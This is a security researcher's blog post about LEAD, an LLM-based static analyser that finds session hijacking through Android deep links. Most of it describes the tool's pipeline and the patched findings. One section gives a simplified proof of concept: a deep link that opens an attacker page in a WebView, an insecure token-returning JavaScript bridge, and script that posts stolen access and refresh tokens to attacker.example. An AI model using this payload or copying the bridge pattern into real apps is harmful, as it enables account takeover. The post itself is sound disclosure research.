---
title: "LEAD: LLM-Based Static Analysis of Session Hijacking via Android Deep Links"
description: "How I used LLMs to statically analyze APKs and found 20 deep link session hijacking vulnerabilities, and how LEAD is structured."
createdAt: 2026-10-06T17:16:03.000Z
tags: ["AI for Security", "Android"]
translation: lead-android-deeplink-ko
---

LEAD will be presented as a poster at CISC-W'26, the 2026 winter conference of the Korea Institute of Information Security & Cryptology (KIISC).

---

![LEAD finds the deep links in an APK and follows one of them to code that loads its URL in a WebView](../../assets/posts/lead-android-deeplink/1.png)

Earlier this year, I worked on a [project](/blog/ai-vulnerability-workflow/) that used AI to find vulnerabilities in open-source code. This time, I wanted to analyze real services whose source code is not public. I picked Android apps as the first target and looked for session hijacking vulnerabilities through deep links.

Even without the original source code, you can decompile an Android app's APK and read the client-side implementation. On the web, you often have to guess how the server behaves from requests and responses alone. With an app, you can read the part that receives and handles input directly in the decompiled code. Among the possible bug classes, deep link vulnerabilities keep showing up in apps, and when one hits, the impact is often serious, such as session hijacking. That is why I chose them as my target.

## What Is a Deep Link?

Sometimes you tap a product link you received in a messenger, and instead of the browser, a shopping app opens and shows that exact product. You land on the right screen without having to open the app and search for the product again. A link that leads to a specific screen or feature of an app like this is called a deep link.

A link can carry which screen the app should show and the values it needs. For example, say an imaginary shopping app opens a product with the following address.

```text
sample://product?id=123
```

`sample` is a URI scheme registered to be handled by this app. The app sees `product` and selects the product screen, then reads `id=123` and shows product 123. If you change `id` to `456` in this example, a different product opens in the same app.

Some links take a search term instead of a product number, and others take a web page address through a `url` parameter. When a link takes a web page address, whoever creates the link can also change which address the app is asked to open. In that case, I check whether the app opens only allowed domains or accepts any external address. I also look at whether the page opens in a separate browser or in a WebView, the web view inside the app.

## Why Deep Links?

An attacker can choose the values that go into a link, while the app that receives and handles them may already have a logged-in user. I wanted to look at the point where an app opens a URL passed in from outside and uses the existing login information along with it.

For example, it would be annoying if you opened a shopping page inside an app and were asked to log in again. So an app may attach an authentication header to WebView requests, or pass the app's token to the web page through a JavaScript bridge. The problem starts when that WebView can also open a page made by an attacker. I need to check whether the authentication header is attached for that page too, and whether that page can request the token through the bridge.

There are also cases that web cookie protections such as `HttpOnly` cannot easily stop. `HttpOnly` is an attribute that prevents JavaScript from reading a cookie directly. But if the app's native code reads the token and returns it to a JavaScript callback, there is no need to read the cookie at all. This separate path, where the app itself hands over authentication information, is what I was interested in.

Problems like this can be traced to some extent from the APK. You start from the Activity that receives the deep link and follow the code that reads the parameters, the router, the code that creates the WebView, and the function that fetches the token. Even without knowing the server internals, you can find code where the client hands a token to the wrong place.

The same-origin policy and cookie protections apply to WebViews too. However, app developers have to decide and restrict on their own which addresses get the authentication header and which pages can use the bridge. Since each app implements this differently, I expected to find places where the check was missing or applied incorrectly.

## Results

I found 20 session hijacking vulnerabilities. Many of the affected apps are widely used services in Korea.

The vulnerabilities came from services in many fields, from shopping, delivery, and content to finance and payments. In one case, the leaked token could be used outside the app to look up the balance and account information of my test account. In a mobile payment service, the leaked credentials could be used to create an authenticated web session and access account data.

I reported the vulnerabilities in Korean services mainly to the Korea Internet & Security Agency (KISA), and confirmed that they have been patched.

How the token leaked differed from app to app. In some cases, an authentication header was attached to requests sent to a URL chosen by the attacker. In others, the attacker's page called the WebView's JavaScript bridge and received the token. There were also cases where native code injected authentication information into the JavaScript of the attacker's page, or sent the token in a POST request to a URL chosen by the attacker.

They were all session hijacking, but the code to check was different. If the token leaks through a header, you have to look at where the request is built. If it leaks through a bridge, you have to look at the registered objects and the methods that can be called. Even when the cases looked the same up to the point where the attacker's page opens, I had to check what happened next separately.

## How LEAD Analyzes an App

LEAD (LLM-based Exploitation of Android Deep-links) is a tool that statically analyzes APKs with LLMs and writes up vulnerability candidates as a report. I then reproduce the paths in the report manually on a real device.

![How LEAD works: it takes an APK, restores the source, and lists external endpoints. It analyzes each endpoint for four vulnerability types, reviews the candidates twice, and follows paths into internal features. It then outputs the selected candidates with code evidence for dynamic verification](../../assets/posts/lead-android-deeplink/2.png)

After decompiling the APK, LEAD extracts the external endpoints. Four types of analysis agents then check each endpoint separately. A static review agent compares the resulting candidates against the code again, and paths that lead to internal features are analyzed further, all the way inside.

I did not feed the entire app code to the agents. Instead, I let them search the decompiled output themselves and read only the files they need. Even a single app has too much code, and most of it is library code that has nothing to do with the endpoint being analyzed.

For example, if an endpoint comes in through a specific Activity, the agent starts by reading the receiving code of that Activity. If that code calls a router, the agent finds the router implementation. If it creates a WebView, the agent looks for the WebView settings and the bridge registration code. The endpoint to analyze is narrowly defined, but the agent can keep reading any other files it needs to understand that endpoint.

## Endpoint Extraction

First, LEAD builds a list of deep links that can be called from outside the app. In LEAD, I call this unit of analysis an endpoint. It records the URI format along with the receiving component, the parameters used, and the location of the related code, and passes them to the next stage.

It starts by checking the `intent-filter` entries and receiving components in the manifest. Then it reads the actual receiving code. Even when URIs come in through the same Activity, they can be handled differently depending on the host or path, and a query parameter can decide the next destination.

For example, say an app handles the following two deep links.

```text
sample://open?type=notice&id=123
sample://open?type=web&url=https%3A%2F%2Fexample.com
```

Both URIs come in through `sample://open`. But the first may read a notice ID and open an app screen, while the second may read a URL and create a WebView. Looking only at the manifest, they share the same entrance, but the code to check and the values an attacker can change are different.

The opposite is also possible. Even if there are several URI shapes, if they are all passed to the same function in the same way, you could end up analyzing the same behavior over and over. So LEAD does not create a separate endpoint just because the string is different. I had it look at the receiving component, the actual branches, and the parameter handling together.

The code locations found in this process are also kept in the extraction result. The purpose is to let the next agent, when it analyzes a `url` parameter, start by opening the method that reads it. If the URI is transformed or handed to another router along the way, that location is recorded too.

Once extraction is done, a separate agent reviews the list. If a branch in the receiving code was missed or the same endpoint was listed twice, it returns the reason. The extraction agent takes that feedback, reads the related code again, and fixes the list.

JADX does not restore every method correctly either. If the Java code has a missing body or a part that was not restored, the agent is instructed to read the corresponding smali. An empty body in the restored source should not lead to the conclusion that the app does not have that behavior.

Any path missed during extraction never reaches the four types of analysis that follow. That is why I added review and re-extraction to this stage.

## Analysis by Vulnerability Type

Even a single deep link involves several kinds of code to check, such as screen transitions, WebViews, and authentication handling. I grouped the code patterns that caused problems in previously disclosed deep link vulnerabilities into four types, and assigned a separate agent to each type.

Every endpoint is passed to all four agents, and each one analyzes its own type independently. When the types overlap and find the same problem, a separate static review agent compares the code again and removes the duplicates.

### Intent Redirection

An Intent is a message object used to request an action from an Android component and pass data to it. This agent looks at whether sensitive information such as a session token ends up with an unintended recipient when the app passes an Intent along. For example, if the app uses a value from the deep link to decide which component to launch and puts a token in the extras, an app chosen by the attacker could receive that Intent.

### WebView Injection

If an attacker's page can be opened in a WebView and that page can also use a bridge that calls the app's authentication functions, the token may be exposed. This agent looks at the bridge features that page can access and what they return. It also checks authentication information attached to WebView requests and tokens injected directly into the page's JavaScript.

### Intent URI Parsing

An `intent://` address can specify which app or screen to launch and which values to pass along. This agent checks whether the app, after parsing the address, uses the externally specified target and values without validating them enough. While the Intent Redirection agent looks at where the Intent and its data are delivered, this one looks at the code that turns an `intent://` string received through a WebView or deep link into an Intent. For example, if the app launches the component written in this string as is, the attacker can even choose internal Activities that cannot be opened from outside.

### Parameter and Logic Forgery

This agent analyzes whether changing the deep link input can manipulate the app's authentication handling, the server it sends requests to, or the conditions for running a sensitive feature. For example, it looks for cases where the address that receives the token can be changed to the attacker's server, or where a sensitive feature can be run without the required confirmation step.

## Further Analysis of Internal Paths

In this post, I distinguish external and internal deep links by whether they can be called directly from outside.

An external deep link is an address that is exposed so that a browser or another app can call it. An internal deep link is a URI or routing path used to call a feature inside the app, and it cannot be called directly from outside. LEAD records these internal entry points as internal endpoints.

In the case of CVE-2023-51219, the WebView opened by `kakaotalk://buy` in KakaoTalk 10.4.3 also handled `intent://` URIs. If you could run JavaScript in this WebView, you could reach even internal components that cannot be launched directly from outside.

After seeing this case, I decided that LEAD should be able to find vulnerabilities not only in endpoints that are directly accessible from outside, but also in internal endpoints reached through a redirect from a public deep link.

So I added a category called `primitive`. It is a result where manipulating the input of a public deep link lets you move to an Activity or internal route that cannot be called directly from outside, and where there is evidence that it could lead to a sensitive feature. The final impact has not been confirmed yet, but a target for further analysis has been found.

For example, consider a public router that takes both a `target`, which points to the internal endpoint to call, and a `url`.

```text
External deep link
  -> The public router reads target and url
  -> It calls the internal endpoint that matches target
  -> The internal endpoint loads url in a WebView
  -> Check the authentication features of the WebView
```

Even after analyzing the public router and finding a path to the internal endpoint, the code that handles the token may be further inside. So once an entry path is found, LEAD also analyzes the behavior of the internal endpoint.

I had LEAD pass the internal endpoints it found, along with the values delivered to them, to the four types of analysis agents to look for vulnerabilities. When a candidate came up, it was examined together with the redirect path found earlier to check whether the problem could be triggered from an external deep link.

## Dynamic Verification

Once a report was ready, I reproduced it manually on a real device logged in with a test account. I checked whether a test page I had prepared would open, whether the token came through, and whether that token authenticated as the test account when used outside the app. Only then did I confirm it as a vulnerability and report it.

### Example: Token Leak Through a WebView Bridge

In one app, the URL parameter of a deep link was passed straight to a WebView inside the app. The attacker's page could call the authentication bridge of this WebView, and the return value contained both the access token and the refresh token.

Below is a simplified reconstruction of the behavior in the report. The addresses and the app-specific object, function, and argument names have been replaced with made-up ones.

```text
sample://open?url=https://attacker.example/page.html
```

The app read the `url` parameter of the deep link and opened that address in its internal WebView. An authentication bridge was also registered on this WebView, so JavaScript on the attacker's page could call the app's authentication function through `AppBridge` as well.

```kotlin
val pageUrl = intent.data?.getQueryParameter("url") ?: return

webView.settings.javaScriptEnabled = true
webView.addJavascriptInterface(sessionBridge, "AppBridge")
webView.loadUrl(pageUrl)
```

`sessionBridge` is an object with the `requestSession()` function shown below. This function takes a request from the web page, renews the token in the app, and returns the result to the page.

```kotlin
@JavascriptInterface
fun requestSession(optionsJson: String) {
    val callback = JSONObject(optionsJson).getString("replyTo")
    sessionManager.renew { responseJson ->
        sendResultToPage(callback, responseJson)
    }
}
```

The web page calls the function with the name of the callback that should receive the result. `sendResultToPage()` in the example above stands for passing the token renewal response to the specified JavaScript callback as a JSON string.

```javascript
function receiveSession(payload) {
    const session = JSON.parse(payload);

    fetch("https://attacker.example/collect", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
            accessToken: session.accessToken,
            refreshToken: session.refreshToken
        })
    });
}

window.AppBridge.requestSession(JSON.stringify({
    replyTo: "receiveSession"
}));
```

When the bridge returns the token renewal response, `receiveSession()` is called. This function takes the access token and refresh token out of the response and sends them in a POST request to `/collect` on the attacker's server. The server receives both tokens in the request body. The logged-in app performs the token renewal, and the JavaScript on the attacker's page sends the result outside.

The problem was that a bridge that returns tokens was exposed as is on a WebView that loads untrusted pages. Even when such a page called it with its own callback, the token renewed by the logged-in app was delivered to that callback. The page did not read a token stored in the app directly. It called the app's authentication feature and took the result.

I reproduced the token leak on a real device, and with the leaked token I could call APIs that require authentication for my test account from outside the app.

## Closing Thoughts

When I started this project, I did not expect to find many deep link vulnerabilities. They are very well known, and I thought the ways to prevent them were relatively simple. But once I actually ran the analysis, similar problems came up in more apps than I expected.

I reported the vulnerabilities and later confirmed that they were patched. However, this project did not lead to credits such as CVEs or KVEs, or to rewards, so I wrapped it up here without further analyzing the LEAD results I had not looked at yet.

After focusing on a single vulnerability type and analyzing it with AI like this, I came to think that attackers may have the advantage for a while, even if both attackers and defenders use AI. Defenders have to block every attack path of the services they protect, while attackers only need to find one exploitable vulnerability in one of countless targets. As AI makes it easier to automate repetitive searching, attackers will likely be able to try the same method on more targets. Something similar could happen with attack vectors other than deep links.

This time I only automated the static analysis, but at first I wanted everything to run automatically, from searching for candidates to reproducing them on a real device. Considering authentication handling, LLM token usage, and efficiency when analyzing many apps at once, I did the dynamic reproduction myself. Next, I want to try vulnerability research that AI carries out from start to finish without human intervention, from finding vulnerabilities to dynamic reproduction and verification.
